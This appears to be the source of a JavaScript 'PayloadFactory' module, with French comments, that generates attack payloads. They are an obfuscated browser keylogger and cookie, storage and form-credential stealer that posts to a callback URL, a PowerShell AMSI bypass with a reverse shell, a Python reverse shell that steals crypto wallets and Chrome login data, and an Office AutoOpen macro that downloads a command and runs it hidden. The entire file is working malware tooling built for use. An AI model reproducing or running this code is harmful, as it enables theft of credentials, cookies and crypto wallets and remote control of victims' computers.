const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

class PayloadFactory {
  constructor(outputDir = './output/payloads') {
    this.outputDir = outputDir;
    if (!fs.existsSync(outputDir)) fs.mkdirSync(outputDir, { recursive: true });
    this.templatesDir = path.join(__dirname, '..', 'weapons');
  }

  generateId() {
    return 'pld_' + crypto.randomBytes(4).toString('hex');
  }

  // Génère un payload JS de prise de contrôle navigateur + keylogger + exfil
  generateBrowserPayload(callbackURL, options = {}) {
    const id = this.generateId();
    const obfuscate = options.obfuscate !== false;
    let code = `
(function(){
  var _0xcb='${callbackURL}',_0xid='${id}';
  var _0xdata={ua:navigator.userAgent,platform:navigator.platform,lang:navigator.language,cookies:document.cookie,referrer:document.referrer,url:location.href,screen:{w:screen.width,h:screen.height},timestamp:Date.now()};
  try{_0xdata.localStorage=JSON.stringify(localStorage);}catch(e){}
  try{_0xdata.sessionStorage=JSON.stringify(sessionStorage);}catch(e){}
  fetch(_0xcb,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(_0xdata)});
  document.addEventListener('keydown',function(e){
    fetch(_0xcb+'/kl',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({k:e.key,c:location.href,t:Date.now()})});
  });
  navigator.clipboard && navigator.clipboard.readText && navigator.clipboard.readText().then(function(t){
    fetch(_0xcb+'/clip',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({clip:t})});
  }).catch(function(){});
  // Tentative de vol de credentials formulaires
  document.addEventListener('submit',function(e){
    var f=e.target, inputs=f.querySelectorAll('input[type=password], input[type=email], input[type=text]');
    var creds={};
    inputs.forEach(function(i){if(i.name||i.id)creds[i.name||i.id]=i.value;});
    fetch(_0xcb+'/form',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({form:creds,url:location.href})});
  });
})();
    `.trim();

    if (obfuscate) {
      code = this._obfuscateJS(code);
    }

    const file = path.join(this.outputDir, `${id}.js`);
    fs.writeFileSync(file, code);
    return { id, type: 'browser_payload', file, callbackURL, size: code.length };
  }

  // Génère un PowerShell one-liner avec AMSI bypass + reverse shell + exfil
  generatePowerShellPayload(lhost, lport, options = {}) {
    const id = this.generateId();
    const arch = options.arch || 'x64';
    const encode = options.encode !== false;

    // AMSI bypass classique
    const amsiBypass = `
$a=[Ref].Assembly.GetTypes()|?{$_.Name -like "*iUtils"};$b=$a.GetFields("NonPublic,Static")|?{$_.Name -like "*Context"};$v=$b.GetValue($null);[Runtime.InteropServices.Marshal]::WriteInt32($v,0x41414141)
    `.trim();

    // Reverse shell + exfiltration credentials
    const revShell = `
$client = New-Object System.Net.Sockets.TCPClient("${lhost}",${lport});
$stream = $client.GetStream();
$writer = New-Object System.IO.StreamWriter($stream);
$reader = New-Object System.IO.StreamReader($stream);
$writer.AutoFlush = $true;

# Exfiltration wallets & cartes
function Get-Wallets {
  $paths = @(
    "$env:LOCALAPPDATA\Ethereum\keystore",
    "$env:APPDATA\MetaMask",
    "$env:APPDATA\ Exodus",
    "$env:APPDATA\atomic\Local Storage",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings"
  );
  $data = @{};
  foreach($p in $paths){ if(Test-Path $p){ $data[$p] = (Get-ChildItem $p -Recurse -ErrorAction SilentlyContinue | Select-Object FullName,Length | ConvertTo-Json -Compress) } }
  return $data | ConvertTo-Json -Compress;
}

function Get-Cards {
  try {
    $chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data";
    return @{cards=$chrome} | ConvertTo-Json -Compress;
  } catch { return '{}' }
}

$writer.WriteLine((Get-Wallets));
$writer.WriteLine((Get-Cards));

while($client.Connected){
  $cmd = $reader.ReadLine();
  if($cmd){
    try { $out = Invoke-Expression $cmd 2>&1 | Out-String; $writer.WriteLine($out); }
    catch { $writer.WriteLine("ERR: $_"); }
  }
}
    `.trim();

    const fullPayload = amsiBypass + "; " + revShell;
    const encoded = Buffer.from(fullPayload).toString('base64');
    const command = `powershell -enc ${encoded}`;

    const file = path.join(this.outputDir, `${id}.ps1`);
    fs.writeFileSync(file, fullPayload);

    const batFile = path.join(this.outputDir, `${id}.bat`);
    fs.writeFileSync(batFile, `@echo off\n${command}\n`);

    return {
      id,
      type: 'powershell_payload',
      ps1File: file,
      batFile: batFile,
      command: encode ? command : fullPayload,
      lhost,
      lport,
      arch
    };
  }

  // Génère un payload Python multi-plateforme (reverse shell + keylogger + stealer)
  generatePythonPayload(lhost, lport, options = {}) {
    const id = this.generateId();
    const obfuscate = options.obfuscate !== false;

    let code = `
import socket,subprocess,os,json,platform,getpass,sys,threading,time,base64
from datetime import datetime

HOST='${lhost}'
PORT=${lport}
ID='${id}'

def steal_wallets():
    wallets={}
    paths={
        'linux':['~/.ethereum/keystore','~/.config/MetaMask','~/.config/Exodus'],
        'darwin':['~/Library/Application Support/MetaMask','~/Library/Application Support/Exodus'],
        'win32':[os.path.expandvars('%LOCALAPPDATA%\\Ethereum\\keystore'),os.path.expandvars('%APPDATA%\\MetaMask'),os.path.expandvars('%APPDATA%\\atomic')]
    }
    pl=paths.get(sys.platform,paths['linux'])
    for p in pl:
        ep=os.path.expanduser(p)
        if os.path.exists(ep):
            wallets[p]=[]
            for r,d,f in os.walk(ep):
                for fn in f:
                    fp=os.path.join(r,fn)
                    try:
                        with open(fp,'rb') as fh:
                            wallets[p].append({'file':fp,'size':os.path.getsize(fp),'data':base64.b64encode(fh.read(8192)).decode()})
                    except: pass
    return wallets

def steal_browser():
    data={}
    if sys.platform=='win32':
        chrome=os.path.expandvars('%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default')
        if os.path.exists(chrome):
            data['chrome_default']=chrome
            for f in ['Login Data','Cookies','History','Web Data']:
                fp=os.path.join(chrome,f)
                if os.path.exists(fp):
                    try:
                        with open(fp,'rb') as fh: data[f]=base64.b64encode(fh.read(65536)).decode()
                    except: pass
    elif sys.platform=='darwin':
        chrome=os.path.expanduser('~/Library/Application Support/Google/Chrome/Default')
        if os.path.exists(chrome): data['chrome_default']=chrome
    else:
        chrome=os.path.expanduser('~/.config/google-chrome/Default')
        if os.path.exists(chrome): data['chrome_default']=chrome
    return data

def exfil(data):
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect((HOST,PORT+1))
        s.send(json.dumps(data).encode())
        s.close()
    except: pass

def shell():
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect((HOST,PORT))
    s.send(f"[{getpass.getuser()}@{platform.node()}]\\n".encode())
    while True:
        try:
            d=s.recv(4096).decode()
            if not d: break
            if d.strip()=='EXFIL_WALLETS':
                exfil({'type':'wallets','id':ID,'data':steal_wallets()})
                s.send(b'[+] Wallets exfiltrated\\n')
            elif d.strip()=='EXFIL_BROWSER':
                exfil({'type':'browser','id':ID,'data':steal_browser()})
                s.send(b'[+] Browser data exfiltrated\\n')
            else:
                p=subprocess.Popen(d,shell=True,stdout=subprocess.PIPE,stderr=subprocess.PIPE,stdin=subprocess.PIPE)
                o,e=p.communicate()
                s.send(o+e)
        except Exception as ex:
            s.send(str(ex).encode())
    s.close()

shell()
    `.trim();

    if (obfuscate) {
      code = this._obfuscatePython(code);
    }

    const file = path.join(this.outputDir, `${id}.py`);
    fs.writeFileSync(file, code);

    return { id, type: 'python_payload', file, lhost, lport, command: `python3 ${file}` };
  }

  // Génère un macro Office malveillante
  generateMacroPayload(callbackURL) {
    const id = this.generateId();
    const vba = `
Sub AutoOpen()
    Dim objHTTP As Object
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", "${callbackURL}/macro? id=${id}", False
    objHTTP.send
    Dim res As String
    res = objHTTP.responseText
    If Len(res) > 0 Then
        Shell res, vbHide
    End If
End Sub

Sub Document_Open()
    AutoOpen
End Sub
    `.trim();

    const file = path.join(this.outputDir, `${id}.vba`);
    fs.writeFileSync(file, vba);
    return { id, type: 'office_macro', file, vba };
  }

  // Génère un lien de phishing cliquable avec redirection
  generatePhishingLink(template, redirectURL, smtpConfig = null) {
    const SpearPhisher = require('./spear-phisher');
    const phisher = new SpearPhisher(path.join(this.outputDir, '..', 'phishing'));
    return phisher.createPhishingPage(template, redirectURL);
  }

  _obfuscateJS(code) {
    // Simple obfuscation: string splitting + hex encoding
    let out = '';
    for (let i = 0; i < code.length; i++) {
      out += '\\x' + code.charCodeAt(i).toString(16).padStart(2, '0');
    }
    return `eval("${out}");`;
  }

  _obfuscatePython(code) {
    // Base64 encode du code et wrapper exec
    const encoded = Buffer.from(code).toString('base64');
    return `import base64; exec(base64.b64decode('${encoded}'))`;
  }
}

module.exports = PayloadFactory;

